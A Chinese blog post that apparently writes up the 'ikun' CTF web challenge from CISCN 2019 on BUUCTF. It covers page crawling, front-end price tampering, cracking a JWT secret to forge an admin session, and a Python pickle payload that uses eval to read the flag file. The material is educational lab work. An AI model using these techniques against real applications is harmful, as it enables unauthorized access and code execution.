---
title: "[CISCN2019 华北赛区 Day1 Web2]ikun"
category: "笔记"
date: "2024-05-30T03:49:00+08:00"
slug: "buu-ciscn2019-web2-ikun"
excerpt: "考点：爬虫，前端逻辑审计，session伪造jwt爆破，python反序列化。打开之后看到提示告诉我们要买到v6但是前几个页面都没有所以我们需要写一个爬虫脚本找到v6所在位置 可以看到在181…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/cover-piano.webp"
cardPosition: "50% 50%"
---

## 考点：爬虫，前端逻辑审计，session伪造jwt爆破，python反序列化

![](/assets/legacy/b5ce4d179335.webp)

打开之后看到提示告诉我们要买到v6但是前几个页面都没有所以我们需要写一个爬虫脚本找到v6所在位置

```python
import requests
url="http://ce2169e7-9c55-4449-97e5-896764fc9746.node5.buuoj.cn:81/shop?page="
for i in range(0,2000):
    r=requests.get(url+str(i))
    print (url+str(i))
    if 'lv6.png' in r.text:
        print (i)
        break
```

![](/assets/legacy/e0c2dd416f3e.webp)

可以看到在181页找到了v6访问过去

![](/assets/legacy/1a763059e1cd.webp)

直接购买显示的是失败的，接着我们去js代码中找到购买逻辑进行更改

![](/assets/legacy/cf412132b100.webp)

看到这里的折扣给他无线放小就可以了。

![](/assets/legacy/a0203b7fd570.webp)

之后我们可以看到有一个非admin，对于这种登录账号的题目我们的第一个反应是去查看session,是否存在伪造。

![](/assets/legacy/e055ae41f0e9.webp)

显然是存在jwt的，放到程序里面https://www.json.cn/jwt/

![](/assets/legacy/ea0b6547c649.webp)

这里我们缺少一个key，这里我看了其他师傅的wp给的是使用脚本进行爆破。

```
https://github.com/brendan-rius/c-jwt-cracker.git
apt-get install libssl-dev
sudo apt-get update
sudo apt-get install libssl-dev
gcc -I /usr/include/openssl -g -std=gnu99 -O3 -c -o main.o main.c
./jwtcrack eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IjEifQ.8iYM4QgkAw4NpjpP8tEn7MBbZoF-Kj8YRbosz3Qrr-Q
```

![](/assets/legacy/6e4fbb98bf5a.webp)

直接可以得到key的值，我们只需要讲名称改为admin即可

![](/assets/legacy/17552c3ab4d5.webp)

之后将新的session放入就可以跳转页面了

![](/assets/legacy/d080b47130f6.webp)

发现直接点击之后没用，于是我们可以在源代码中发现hint

![](/assets/legacy/af5c8e4dfb03.webp)

我们直接访问之后可以发现下载了个压缩包打开之后可以看到源码

![](/assets/legacy/3475c92b53a9.webp)

最终在admin中发现了python反序列化。

```
pickle提供了一个简单的持久化功能。可以将对象以文件的形式存放在磁盘上。

pickle模块只能在python中使用，python中几乎所有的数据类型（列表，字典，集合，类等）都可以用pickle来序列化，
pickle序列化后的数据，可读性差，人一般无法识别。

p = pickle.loads(urllib.unquote(become))

urllib.unquote:将存入的字典参数编码为URL查询字符串，即转换成以key1 = value1 & key2 = value2的形式
pickle.loads(bytes_object): 从字节对象中读取被封装的对象，并返回
```

我看了师傅们的博客之后的理解就是，我们构建一个类，类里面的\_\_reduce\_\_python魔术方法会在该类被反序列化的时候会被调用

```
Pickle模块中最常用的函数为：

（1）pickle.dump(obj, file, [,protocol])

        函数的功能：将obj对象序列化存入已经打开的file中。

       参数讲解：

    obj：想要序列化的obj对象。
    file:文件名称。
    protocol：序列化使用的协议。如果该项省略，则默认为0。如果为负值或HIGHEST_PROTOCOL，则使用最高的协议版本。

（2）pickle.load(file)

        函数的功能：将file中的对象序列化读出。

        参数讲解：

    file：文件名称。

（3）pickle.dumps(obj[, protocol])

       函数的功能：将obj对象序列化为string形式，而不是存入文件中。

       参数讲解：

    obj：想要序列化的obj对象。
    protocal：如果该项省略，则默认为0。如果为负值或HIGHEST_PROTOCOL，则使用最高的协议版本。

（4）pickle.loads(string)

       函数的功能：从string中读出序列化前的obj对象。

       参数讲解：

    string：文件名称。

     【注】 dump() 与 load() 相比 dumps() 和 loads() 还有另一种能力：dump()函数能一个接着一个地将几个对象序列化存储到同一个文件中，随后调用load()来以同样的顺序反序列化读出这些对象。
```

最后的exp为

```python
import pickle
import urllib

class payload(object):
    def __reduce__(self):
        return (eval, ("open('/flag.txt', 'r').read()", ))

a = pickle.dumps(payload())
a = urllib.quote(a)
print(a)
```

放到kali中用python2跑一下

![](/assets/legacy/89d3d0ba114f.webp)

然后我们对网页进行抓包

![](/assets/legacy/98190f3e7757.webp)

将其中的become的值更改为我们跑出来的就好了

![](/assets/legacy/3a1b11fbf64a.webp)

得到flag
